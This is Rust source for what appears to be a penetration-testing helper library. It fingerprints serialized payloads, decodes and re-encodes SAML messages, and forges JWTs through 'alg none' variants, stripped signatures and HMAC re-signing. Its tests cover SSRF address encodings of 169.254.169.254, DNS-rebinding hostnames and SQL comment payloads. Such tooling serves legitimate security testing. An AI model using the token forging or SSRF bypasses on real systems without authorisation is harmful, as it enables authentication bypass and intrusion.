    if b.starts_with(b"\xac\xed\x00\x05") {
        return ("java-serialized", "starts with aced0005".into());
    }
    if b.starts_with(b"\x00\x01\x00\x00\x00\xff\xff\xff\xff") {
        return (
            "dotnet-binaryformatter",
            "starts with 0001000000ffffffff".into(),
        );
    }
    if b.starts_with(b"\xff\x01") {
        return (
            "dotnet-viewstate",
            "starts with ff01 (LosFormatter/ObjectStateFormatter)".into(),
        );
    }
    if b.len() > 2 && b[0] == 0x80 && (2..=5).contains(&b[1]) {
        return (
            "python-pickle",
            format!("starts with 80{:02x} (pickle protocol {})", b[1], b[1]),
        );
    }
    if b.starts_with(b"\x04\x08") {
        return ("ruby-marshal", "starts with 0408 (Marshal 4.8)".into());
    }
    let t = String::from_utf8_lossy(b);
    if Regex::new(r#"^(O:\d+:"|a:\d+:\{|s:\d+:"|i:\d+;|b:[01];|C:\d+:")"#)
        .is_ok_and(|re| re.is_match(&t))
    {
        return (
            "php-serialized",
            format!(
                "PHP serialize() syntax {}",
                t.chars().take(12).collect::<String>()
            ),
        );
    }
    if t.contains("_$$ND_FUNC$$_") {
        return ("node-serialize", "contains _$$ND_FUNC$$_".into());
    }
    if Regex::new(r"!!python/|!!javax?\.|!ruby/(object|hash)").is_ok_and(|re| re.is_match(&t)) {
        return ("yaml-typed", "YAML with language type tags".into());
    }
    if Regex::new(r#""\$type"\s*:"#).is_ok_and(|re| re.is_match(&t)) {
        return ("dotnet-json-typed", "JSON with $type".into());
    }
    if Regex::new(r#""@(class|type)"\s*:|\["java\."#).is_ok_and(|re| re.is_match(&t)) {
        return ("java-json-typed", "JSON with @class/@type".into());
    }
    ("unknown", String::new())
}

fn next_for(fmt: &str) -> &'static str {
    match fmt {
        "java-serialized" => "deserialization.md > Java",
        "dotnet-binaryformatter" => "deserialization.md > .NET",
        "dotnet-viewstate" => "deserialization.md > .NET (ViewState)",
        "dotnet-json-typed" => "deserialization.md > .NET",
        "php-serialized" => "deserialization.md > PHP",
        "python-pickle" => "deserialization.md > Python",
        "ruby-marshal" => "deserialization.md > Ruby",
        "node-serialize" => "deserialization.md > Node",
        "yaml-typed" => "deserialization.md > YAML",
        "java-json-typed" => "deserialization.md > Java (JSON polymorphic)",
        "flask-session" => {
            "web-auth session.md (signed cookie, not a deserialization sink unless the secret is known)"
        }
        "jwt" => "api-security skill (JWT)",
        _ => "not a known serialization format",
    }
}

fn b64_lenient(s: &str) -> Option<Vec<u8>> {
    let cleaned: String = s.chars().filter(|c| !c.is_whitespace()).collect();
    if cleaned.len() < 8
        || !cleaned
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || "+/_-=".contains(c))
    {
        return None;
    }
    if cleaned.contains('-') || cleaned.contains('_') {
        BASE64_URL.decode(cleaned.trim_end_matches('=')).ok()
    } else {
        BASE64_STD_LENIENT
            .decode(cleaned.trim_end_matches('='))
            .ok()
    }
}

fn deser_fingerprint(raw: &str) -> Fallible<Dynamic> {
    let mut s = raw.trim().to_owned();
    if s.is_empty() {
        return Err("deser_fingerprint: empty input".into());
    }
    if s.contains('%') {
        let bytes: Vec<u8> = s.bytes().collect();
        if let Ok(decoded) = crate::codec::percent_decode(&bytes, false, "deser_fingerprint") {
            s = String::from_utf8_lossy(&decoded).into_owned();
        }
    }
    let re_jwt = Regex::new(r"^eyJ[\w-]*\.eyJ[\w-]*\.[\w-]*$").expect("regex");
    let re_flask = Regex::new(r"^\.?eJ[\w-]+\.[\w-]+\.[\w-]+$").expect("regex");
    let result: (&str, String, &str) = if re_jwt.is_match(&s) {
        ("jwt", "three base64url parts starting eyJ".into(), "text")
    } else if re_flask.is_match(&s) {
        (
            "flask-session",
            "itsdangerous payload.timestamp.signature".into(),
            "text",
        )
    } else if s.starts_with("/wE") {
        (
            "dotnet-viewstate",
            "base64 starts /wE (ff01)".into(),
            "base64",
        )
    } else {
        let (fmt, ev) = class_bytes(s.as_bytes());
        if fmt != "unknown" {
            (fmt, ev, "text")
        } else if s.len().is_multiple_of(2) && s.chars().all(|c| c.is_ascii_hexdigit()) {
            let bytes: Vec<u8> = (0..s.len())
                .step_by(2)
                .filter_map(|i| u8::from_str_radix(&s[i..i + 2], 16).ok())
                .collect();
            let (fmt, ev) = class_bytes(&bytes);
            if fmt != "unknown" {
                (fmt, ev, "hex")
            } else {
                detect_b64(&s)
            }
        } else {
            detect_b64(&s)
        }
    };
    dyn_from(
        serde_json::json!({
            "ok": true, "format": result.0, "encoding": result.2, "evidence": result.1, "next": next_for(result.0),
        }),
        "deser_fingerprint",
    )
}

fn detect_b64(s: &str) -> (&'static str, String, &'static str) {
    let rails = s.split("--").next().unwrap_or(s);
    let Some(dec) = b64_lenient(rails) else {
        return (
            "unknown",
            "no known magic bytes or syntax".into(),
            "unknown",
        );
    };
    if dec.starts_with(b"\x1f\x8b")
        && let Ok(inner) = crate::compress::gzip_decompress(&dec)
    {
        let (fmt, ev) = class_bytes(&inner);
        if fmt != "unknown" {
            return (fmt, format!("{ev} after gzip"), "base64+gzip");
        }
    }
    if let Ok(inner) = crate::compress::zlib_decompress(&dec) {
        let (fmt, ev) = class_bytes(&inner);
        if fmt != "unknown" {
            return (fmt, format!("{ev} after zlib"), "base64+zlib");
        }
    }
    let (fmt, ev) = class_bytes(&dec);
    if fmt != "unknown" {
        let enc = if rails == s {
            "base64"
        } else {
            "base64 (Rails signed cookie: data--digest)"
        };
        return (fmt, ev, enc);
    }
    (
        "unknown",
        "no known magic bytes or syntax".into(),
        "unknown",
    )
}

fn saml_to_xml(value: &str) -> Result<(Vec<u8>, &'static str), String> {
    let mut v = value.trim().to_owned();
    if v.contains('%') {
        let bytes: Vec<u8> = v.bytes().collect();
        if let Ok(decoded) = crate::codec::percent_decode(&bytes, false, "saml_decode") {
            v = String::from_utf8_lossy(&decoded).into_owned();
        }
    }
    let cleaned: String = v.chars().filter(|c| !c.is_whitespace()).collect();
    let raw = BASE64_STD_LENIENT
        .decode(&cleaned)
        .or_else(|_| BASE64_URL.decode(cleaned.trim_end_matches('=')))
        .map_err(|e| format!("saml_decode: not base64: {e}"))?;
    if raw
        .iter()
        .position(|b| !b.is_ascii_whitespace())
        .is_some_and(|i| raw[i] == b'<')
    {
        return Ok((raw, "post"));
    }
    crate::compress::deflate_decompress(&raw)
        .or_else(|_| crate::compress::zlib_decompress(&raw))
        .map(|xml| (xml, "redirect"))
        .map_err(|e| {
            format!(
                "saml_decode: decoded bytes are neither XML nor DEFLATE data of a usable size: {e}"
            )
        })
}

fn saml_decode(value: &str) -> Fallible<Dynamic> {
    let (xml, binding) = saml_to_xml(value).map_err(Into::<Box<rhai::EvalAltResult>>::into)?;
    let text = String::from_utf8_lossy(&xml).into_owned();
    let upper = text.to_uppercase();
    let mut info = serde_json::Map::new();
    info.insert("ok".into(), true.into());
    info.insert("binding".into(), binding.into());
    info.insert("xml".into(), text.clone().into());
    info.insert("has_doctype".into(), upper.contains("<!DOCTYPE").into());
    if upper.contains("<!DOCTYPE") {
        info.insert(
            "parse_error".into(),
            "DOCTYPE present: not parsed (possible XXE vector, see web-injection xxe)".into(),
        );
        return dyn_from(serde_json::Value::Object(info), "saml_decode");
    }
    let first_tag =
        Regex::new(r"<\s*(?:[A-Za-z0-9_.-]+:)?([A-Za-z_][A-Za-z0-9_.-]*)").expect("regex");
    if let Some(c) = first_tag.captures(&text) {
        info.insert("root".into(), c[1].to_owned().into());
    }
    let attr = |name: &str| -> String {
        Regex::new(&format!(r#"(?i)\b{}=\"([^\"]*)\""#, regex::escape(name)))
            .ok()
            .and_then(|re| re.captures(&text).map(|c| c[1].to_owned()))
            .unwrap_or_default()
    };
    info.insert("destination".into(), attr("Destination").into());
    info.insert("in_response_to".into(), attr("InResponseTo").into());
    let element_text = |tag: &str| -> String {
        Regex::new(&format!(
            r"(?is)<(?:[A-Za-z0-9_.-]+:)?{tag}[^>]*>(.*?)</(?:[A-Za-z0-9_.-]+:)?{tag}>"
        ))
        .ok()
        .and_then(|re| re.captures(&text).map(|c| regex_replace_tags(&c[1], tag)))
        .unwrap_or_default()
    };
    info.insert(
        "issuer".into(),
        element_text("Issuer").trim().to_owned().into(),
    );
    info.insert(
        "name_id".into(),
        element_text("NameID").trim().to_owned().into(),
    );
    info.insert(
        "signed_response".into(),
        Regex::new(r"(?i)<(?:[A-Za-z0-9_.-]+:)?Signature\b")
            .ok()
            .is_some_and(|re| re.is_match(&text))
            .into(),
    );
    let assertions = Regex::new(r"(?i)<(?:[A-Za-z0-9_.-]+:)?Assertion\b")
        .map(|re| re.find_iter(&text).count())
        .unwrap_or(0);
    info.insert("assertions".into(), assertions.into());
    let aud = Regex::new(
        r"(?is)<(?:[A-Za-z0-9_.-]+:)?Audience[^>]*>(.*?)</(?:[A-Za-z0-9_.-]+:)?Audience>",
    )
    .map(|re| {
        re.captures_iter(&text)
            .map(|c| c[1].trim().to_owned())
            .collect::<Vec<_>>()
    })
    .unwrap_or_default();
    info.insert("audience".into(), serde_json::json!(aud));
    dyn_from(serde_json::Value::Object(info), "saml_decode")
}

fn regex_replace_tags(inner: &str, tag: &str) -> String {
    Regex::new(r"(?is)<[^>]*>")
        .map(|re| re.replace_all(inner, "").into_owned())
        .unwrap_or_else(|_| {
            let _ = tag;
            inner.to_owned()
        })
}

fn saml_encode(xml: &Dynamic, binding: &str, urlencode: bool) -> Fallible<String> {
    let mut data = with_bytes(xml, "saml_encode", <[u8]>::to_vec)?;
    if binding == "redirect" {
        let mut enc = DeflateEncoder::new(Vec::new(), Compression::best());
        std::io::Write::write_all(&mut enc, &data).map_err(|e| format!("saml_encode: {e}"))?;
        data = enc.finish().map_err(|e| format!("saml_encode: {e}"))?;
    } else if binding != "post" {
        return Err("saml_encode: binding must be post or redirect".into());
    }
    let value = base64::engine::general_purpose::STANDARD.encode(&data);
    if urlencode {
        Ok(pct_encode_all_but_unreserved(&value))
    } else {
        Ok(value)
    }
}

fn apply_patch(target: &mut serde_json::Map<String, serde_json::Value>, patch: &Map) {
    for (k, v) in patch.iter() {
        if v.is_unit() {
            target.remove(k.as_str());
        } else if let Ok(rendered) = serde_json::to_value(v) {
            target.insert(k.to_string(), rendered);
        }
    }
}

fn jwt_forge(token: &str, mode: &str, opts: &Map) -> Fallible<Dynamic> {
    let parts: Vec<&str> = token.trim().split('.').collect();
    if parts.len() < 2 {
        return Err("jwt_forge: expected a dot-separated JWT".into());
    }
    let decode_json = |part: &str| -> Result<serde_json::Map<String, serde_json::Value>, String> {
        let raw = BASE64_URL
            .decode(part)
            .map_err(|e| format!("jwt_forge: segment: {e}"))?;
        let v: serde_json::Value =
            serde_json::from_slice(&raw).map_err(|e| format!("jwt_forge: segment: {e}"))?;
        match v {
            serde_json::Value::Object(m) => Ok(m),
            _ => Err("jwt_forge: segment is not a JSON object".into()),
        }
    };
    let mut header = decode_json(parts[0]).map_err(Into::<Box<rhai::EvalAltResult>>::into)?;
    let payload_seg = if let Some(claims) = opts.get("claims") {
        let base: Option<serde_json::Map<String, serde_json::Value>> = decode_json(parts[1]).ok();
        let orig_payload = base.clone();
        let mut payload = base.ok_or("jwt_forge: payload is not JSON")?;
        if let Some(p) = claims.clone().try_cast::<Map>() {
            apply_patch(&mut payload, &p);
        }
        let _ = orig_payload;
        BASE64_URL.encode(serde_json::to_vec(&payload).map_err(|e| format!("jwt_forge: {e}"))?)
    } else {
        parts[1].to_owned()
    };
    if let Some(header_patch) = opts.get("header").and_then(|v| v.clone().try_cast::<Map>()) {
        apply_patch(&mut header, &header_patch);
    }
    let enc = |m: &serde_json::Map<String, serde_json::Value>| -> Fallible<String> {
        let bytes = serde_json::to_vec(m).map_err(|e| format!("jwt_forge: {e}"))?;
        Ok(BASE64_URL.encode(bytes))
    };
    let mut tokens = Vec::new();
    match mode {
        "none" => {
            let orig_sig = parts.get(2).copied().unwrap_or("");
            for alg in ["none", "None", "NONE", "nOnE"] {
                let mut h = header.clone();
                h.insert("alg".into(), alg.into());
                tokens.push(serde_json::json!({"label": format!("alg {alg}"), "token": format!("{}.{payload_seg}.", enc(&h)?)}));
            }
            let mut h = header.clone();
            h.insert("alg".into(), "none".into());
            tokens.push(serde_json::json!({"label": "alg none + original signature", "token": format!("{}.{payload_seg}.{orig_sig}", enc(&h)?)}));
        }
        "strip" => {
            let header_seg = match opts.contains_key("header") {
                true => enc(&header)?,
                false => parts[0].to_owned(),
            };
            tokens.push(serde_json::json!({"label": "empty signature", "token": format!("{header_seg}.{payload_seg}.")}));
        }
        "hs" => {
            let alg = get_str(
                opts,
                "alg",
                header
                    .get("alg")
                    .and_then(|v| v.as_str())
                    .unwrap_or("HS256")
                    .to_owned()
                    .as_str(),
            );
            let key = if get_bool(opts, "empty_key") {
                Vec::new()
            } else {
                match opts.get("key") {
                    Some(v) => with_bytes(v, "jwt_forge", <[u8]>::to_vec)?,
                    None => return Err("jwt_forge: hs needs opts.key or opts.empty_key".into()),
                }
            };
            // The server verifies by what the header says; a patched one keeps what the caller wrote.
            let is_patched = opts
                .get("header")
                .and_then(|v| v.read_lock::<Map>())
                .is_some_and(|patch| patch.contains_key("alg"));
            if !is_patched {
                header.insert("alg".into(), alg.clone().into());
            }
            let header_seg = enc(&header)?;
            let signing_input = format!("{header_seg}.{payload_seg}");
            let sig = match alg.to_ascii_uppercase().as_str() {
                "HS256" => {
                    let mut mac = <Hmac<Sha256> as hmac::digest::KeyInit>::new_from_slice(&key)
                        .map_err(|e| format!("jwt_forge: {e}"))?;
                    mac.update(signing_input.as_bytes());
                    mac.finalize().into_bytes().to_vec()
                }
                "HS384" => {
                    let mut mac = <Hmac<Sha384> as hmac::digest::KeyInit>::new_from_slice(&key)
                        .map_err(|e| format!("jwt_forge: {e}"))?;
                    mac.update(signing_input.as_bytes());
                    mac.finalize().into_bytes().to_vec()
                }
                "HS512" => {
                    let mut mac = <Hmac<Sha512> as hmac::digest::KeyInit>::new_from_slice(&key)
                        .map_err(|e| format!("jwt_forge: {e}"))?;
                    mac.update(signing_input.as_bytes());
                    mac.finalize().into_bytes().to_vec()
                }
                other => {
                    return Err(format!(
                        "jwt_forge: unsupported alg {other} (HS256, HS384, HS512, none)"
                    )
                    .into());
                }
            };
            tokens.push(serde_json::json!({
                "label": alg.to_owned(),
                "token": format!("{signing_input}.{}", BASE64_URL.encode(&sig)),
            }));
        }
        other => {
            return Err(format!("jwt_forge: mode must be none, strip or hs, got {other:?}").into());
        }
    }
    let first = tokens
        .first()
        .and_then(|t| t["token"].as_str())
        .unwrap_or("")
        .to_owned();
    dyn_from(
        serde_json::json!({"ok": true, "token": first, "tokens": tokens}),
        "jwt_forge",
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn lookalikes_folds_fullwidth_and_case() {
        let map = lookalikes("find", &Map::new());
        let text = serde_json::to_string(&map).expect("json");
        assert!(text.contains("fullwidth"), "{text}");
        assert!(text.contains('f'), "{text}");
    }

    #[test]
    fn ip_variants_lists_decimal_and_octal() {
        let d = ip_variants("169.254.169.254", &Map::new()).expect("ok");
        let text = serde_json::to_string(&d).expect("json");
        assert!(text.contains("2852039166"), "{text}");
        assert!(text.contains("0251.0376.0251.0376"), "{text}");
    }

    #[test]
    fn rebind_round_trip() {
        let host = rebind_hosts("10.0.0.1", "127.0.0.1").expect("host");
        assert_eq!(host, "0a000001.7f000001.rbndr.us");
        let dec = rebind_decode(&host).expect("decode");
        let text = serde_json::to_string(&dec).expect("json");
        assert!(
            text.contains("10.0.0.1") && text.contains("127.0.0.1"),
            "{text}"
        );
    }

    #[test]
    fn what_a_script_gives_has_a_limit() {
        use std::io::Write as _;
        let mut bomb = flate2::write::DeflateEncoder::new(Vec::new(), flate2::Compression::best());
        let chunk = vec![b'A'; 1 << 20];
        for _ in 0..8 {
            bomb.write_all(&chunk).expect("written");
        }
        let bomb = BASE64_STD_LENIENT.encode(bomb.finish().expect("bomb"));
        assert!(saml_decode(&bomb).is_err(), "8 MiB");

        assert!(border_forms("sql", &"a b ".repeat(256), &Map::new()).is_ok());
        assert!(border_forms("sql", &"a b ".repeat(257), &Map::new()).is_err());
        let regions = |n: usize| {
            let specs: Vec<Dynamic> = (0..n).map(|i| format!("r{i}=<{i}X>").into()).collect();
            Map::from_iter([("region".into(), Dynamic::from_array(specs))])
        };
        let forms = border_forms("none", "x", &regions(MAX_REGIONS)).expect("forms");
        let forms: serde_json::Value = rhai::serde::from_dynamic(&forms).expect("JSON");
        assert!(forms.to_string().contains("nested r31"), "{forms}");
        assert!(border_forms("none", "x", &regions(MAX_REGIONS + 1)).is_err());
    }

    /// What the header says is what the token is signed or stripped with.
    #[test]
    fn a_forged_header_fits_the_signature() {
        let part = |text: &str| BASE64_URL.encode(text);
        let token = format!(
            "{}.{}.sig",
            part(r#"{"alg":"RS256","kid":"1"}"#),
            part("{}")
        );
        let header = |mode: &str, opts: &[(&str, Dynamic)]| -> serde_json::Value {
            let opts: Map = opts.iter().map(|(k, v)| ((*k).into(), v.clone())).collect();
            let out = jwt_forge(&token, mode, &opts).expect("a token");
            let out: serde_json::Value = rhai::serde::from_dynamic(&out).expect("JSON");
            let first = out["token"].as_str().expect("token").split('.').next();
            let json = BASE64_URL.decode(first.expect("header")).expect("base64");
            serde_json::from_slice(&json).expect("JSON")
        };
        let key = || ("key", Dynamic::from("k"));
        let patch = |alg: &str| {
            let patch = Map::from_iter([("alg".into(), alg.into()), ("kid".into(), "2".into())]);
            ("header", Dynamic::from_map(patch))
        };
        assert_eq!(
            header("hs", &[key(), ("alg", "HS256".into())])["alg"],
            "HS256"
        );
        let kept = header("hs", &[key(), ("alg", "HS256".into()), patch("RS256")]);
        assert_eq!(kept["alg"], "RS256", "asked for");
        assert_eq!(header("strip", &[])["kid"], "1");
        assert_eq!(header("strip", &[patch("RS256")])["kid"], "2");
    }

    #[test]
    fn border_forms_has_sql_comment_family() {
        let d = border_forms("sql", "pin", &Map::new()).expect("ok");
        let text = serde_json::to_string(&d).expect("json");
        assert!(text.contains("string>comment"), "{text}");
        assert!(text.contains("encoded url_all"), "{text}");
    }

    #[test]
    fn deser_fingerprint_finds_php_and_jwt() {
        let php = deser_fingerprint(r#"O:8:"stdClass":0:{}"#).expect("ok");
        assert!(
            serde_json::to_string(&php)
                .unwrap()
                .contains("php-serialized")
        );
        let jwt = deser_fingerprint("eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.abc").expect("ok");
        assert!(serde_json::to_string(&jwt).unwrap().contains("\"jwt\""));
    }

    #[test]
    fn saml_round_trip() {
        let xml = r#"<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" Destination="https://sp.example/acs"><saml:Issuer>https://idp.example</saml:Issuer><saml:Assertion><saml:Subject><saml:NameID>alice@example.test</saml:NameID></saml:Subject></saml:Assertion></samlp:Response>"#;
        for binding in ["post", "redirect"] {
            let enc = saml_encode(&Dynamic::from(xml.to_owned()), binding, true).expect("encode");
            let dec = saml_decode(&enc).expect("decode");
            let text = serde_json::to_string(&dec).expect("json");
            assert!(text.contains(binding), "{text}");
            assert!(text.contains("alice@example.test"), "{text}");
            assert!(text.contains("\"root\":\"Response\""), "{text}");
        }
    }

    #[test]
    fn jwt_forge_none_and_hs() {
        let token = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.sig";
        let none = jwt_forge(token, "none", &Map::new()).expect("none");
        let text = serde_json::to_string(&none).expect("json");
        assert!(text.contains("eyJhbGciOiJub25lIn0"), "{text}");
        let mut opts = Map::new();
        opts.insert("key".into(), "s3cret".into());
        let hs = jwt_forge(token, "hs", &opts).expect("hs");
        let signed = serde_json::to_string(&hs).expect("json");
        assert!(signed.contains("\"token\""), "{signed}");
        assert!(!signed.contains(".sig"), "{signed}");
    }
}
